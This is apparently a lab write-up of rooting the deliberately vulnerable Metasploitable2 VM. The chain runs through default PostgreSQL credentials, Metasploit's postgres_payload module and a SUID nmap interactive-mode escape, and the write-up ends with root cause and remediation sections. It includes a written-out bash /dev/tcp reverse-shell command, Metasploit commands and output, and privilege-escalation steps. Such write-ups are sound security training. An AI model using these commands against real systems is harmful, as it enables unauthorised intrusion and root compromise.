# #Metasploitable2 
# Metasploitable2 - PostgreSQL Weak Credentials to Root

Dec 23, 2026 · @Pasindu

![[Pasted image 20261223232847.png]]
## Summary

Gaining a foothold on Metasploitable2 through PostgreSQL’s default credentials, executing code as the database’s OS user via PostgreSQL’s dynamic shared-library loading, then escalating to root through a misconfigured SUID `nmap` binary running a legacy interactive mode.

| Field | Value |
| --- | --- |
| Target | Metasploitable2 (`192.168.56.101`) |
| Service | PostgreSQL 8.3.1 (port 5432) |
| Vulnerability class | Default/weak DB credentials leading to PostgreSQL UDF (shared library) code execution; local privilege escalation via a misconfigured SUID binary |
| CVE | None assigned — this chain abuses weak credentials and a legitimate PostgreSQL feature, plus an insecure SUID configuration |
| Impact | Remote code execution as the database’s OS user, escalating to unauthenticated root |
| Tooling | Kali Linux, `psql`, Metasploit Framework, manual SUID enumeration |

**Scope note:** Metasploitable2 is a deliberately vulnerable VM distributed specifically for security training in an isolated lab network (`192.168.56.0/24`, host-only). No third-party or production system was touched in this exercise.

## Background

Metasploitable2 ships PostgreSQL 8.3.1 configured with the well-known default credentials `postgres` / `postgres`, reachable over the network. A PostgreSQL superuser can load and execute an arbitrary compiled shared library as a database function — a legitimate feature meant for extending the server, but a direct code-execution primitive when the credentials protecting it are default or weak. Metasploit’s `postgres_payload` module automates this: it logs in, uploads a small shared object, and uses it to spawn a payload.

Separately, Metasploitable2 leaves several binaries SUID root, including an old build of `nmap` (v4.53). Versions of Nmap before interactive mode was removed support `nmap --interactive`, a mode with its own `!<command>` shell escape. When the binary running it is SUID root, that escape runs as root.

## Steps

### 1. Manual recon with psql

```
$ psql -h 192.168.56.101 -p 5432 -U postgres -W
Password:
psql (18.7 (Debian 18.7-1), server 8.3.1)
WARNING: psql major version 18, server major version 8.3.
         Some psql features might not work.
```

The default credentials (`postgres`/`postgres`) authenticate successfully, confirming unauthenticated-equivalent database access as `current_user = postgres`:

```
postgres=# SELECT current_user;
 current_user
---------------
 postgres
(1 row)
```

A manual attempt to get code execution via PostgreSQL’s `COPY ... TO PROGRAM` fails, since that feature was only added in PostgreSQL 9.3 and this target runs 8.3.1:

```
postgres=# COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/192.168.56.1/4444 0>&1"';
ERROR:  syntax error at or near "PROGRAM"
```

This version mismatch is the reason to fall back on an exploitation path suited to older PostgreSQL releases — Metasploit’s dedicated module.

![[Pasted image 20261222135105.png|700]]


### 2. Search Metasploit for a matching module

```
msf > search postgres
```

Module **40**, `exploit/linux/postgres/postgres_payload` (“PostgreSQL for Linux Payload Execution”), ranked **excellent**, fits a Linux PostgreSQL target running with default credentials.

![[Pasted image 20261222135207.png|700]]

### 3. Review module and payload options

![[Pasted image 20261222135251.png|700]]

```
msf > use 40
msf exploit(linux/postgres/postgres_payload) > show options
```

Relevant options: `DATABASE`/`PASSWORD`/`USERNAME` default to `postgres`, `RPORT` defaults to `5432`. The payload (`linux/x86/meterpreter/reverse_tcp`) needs `LHOST` and `LPORT` (default 4444).

![[Pasted image 20261222135338.png|700]]


### 4. Configure target and listener

```
msf exploit(linux/postgres/postgres_payload) > set RHOSTS 192.168.56.101
msf exploit(linux/postgres/postgres_payload) > set LHOST 192.168.56.1
```

![[Pasted image 20261222135357.png|700]]


### 5. Exploit — code execution as the database’s OS user

```
msf exploit(linux/postgres/postgres_payload) > exploit
```

```
[*] Started reverse TCP handler on 192.168.56.1:4444
[*] 192.168.56.101:5432 - PostgreSQL 8.3.1 on i486-pc-linux-gnu, compiled by GCC cc (GCC) 4.2.3 (Ubuntu 4.2.3-2ubuntu4)
[*] 192.168.56.101:5432 - Uploaded as /tmp/beifHBky.so, should be cleaned up automatically
[*] Sending stage (1079144 bytes) to 192.168.56.101
[*] Meterpreter session 1 opened (192.168.56.1:4444 -> 192.168.56.101:55756) at 2026-12-22 13:47:57 +0530

meterpreter > shell
Process 12813 created.
Channel 1 created.
```

The module authenticates with the default credentials, uploads a compiled shared library, and has PostgreSQL load it as a function — executing the payload with the privileges of the OS account PostgreSQL runs as.

![[Pasted image 20261222135435.png|700]]


### 6. Enumerate for privilege escalation

```
find / -perm -4000 2>/dev/null
```

The listing of SUID binaries includes a number of expected system tools — and, notably, `/usr/bin/nmap`.

![[Pasted image 20261222135502.png|700]]


### 7. Escalate via legacy Nmap interactive mode

```
nmap --interactive
nmap> !sh
```

Nmap’s old interactive mode drops to a shell on `!sh`. Because the `nmap` binary is SUID root, that shell inherits root privileges:

```
whoami
root
```

![[Pasted image 20261222135521.png]]


## Root Cause

This compromise is a chain of two separate weaknesses rather than one software bug:

1. **Default/weak PostgreSQL credentials** exposed the database to anyone on the network, and PostgreSQL’s dynamic shared-library loading — a feature meant for legitimate server extension — gave an authenticated superuser a direct path to arbitrary code execution on the host.
2. **An unnecessary SUID bit on `/usr/bin/nmap`**, combined with an old Nmap build that still shipped the `--interactive` mode and its `!<command>` shell escape, turned a local foothold into full root with no further exploitation needed.

Neither step depends on a memory-corruption bug or a patchable CVE; both are configuration failures.

## Impact

Complete, remote compromise of the host: initial code execution as the PostgreSQL service account, escalating to unauthenticated root — full read/write access to the filesystem, ability to pivot further into the network, install persistence, or use the host as a foothold for lateral movement.

## Remediation

- **Change default database credentials** immediately after install; never leave `postgres`/`postgres` reachable from the network.
- **Restrict `pg_hba.conf`** to require strong authentication and limit which hosts may connect, especially for superuser accounts.
- **Upgrade PostgreSQL** to a currently supported release and keep it patched.
- **Remove unnecessary SUID bits**: `chmod -s /usr/bin/nmap` — Nmap does not need to run setuid for normal scanning.
- **Upgrade Nmap**: current releases removed interactive mode entirely because of exactly this abuse pattern.
- **Periodically audit SUID binaries** (`find / -perm -4000`) as a standard hardening check, since a single forgotten SUID flag can undo otherwise solid defenses.
- **Network segmentation and monitoring**: database ports should not be reachable from untrusted networks, and unexpected outbound reverse-shell connections are a strong detection signal.

## Lessons Learned

Full compromises rarely need a flashy CVE — a chain of ordinary misconfigurations (default credentials plus an unneeded SUID bit) is often enough. This exercise is a good follow-on to a single-CVE exploit because it reinforces two habits that matter on every later engagement: never skip credential checks on exposed services, and always enumerate SUID binaries once a shell is obtained, since legacy “interactive mode” or debug features in otherwise-trusted tools are a recurring local-privesc pattern.

---

*Tested entirely within an isolated local lab (Metasploitable2 on a host-only VirtualBox/VMware network) for educational purposes only.*


---
---

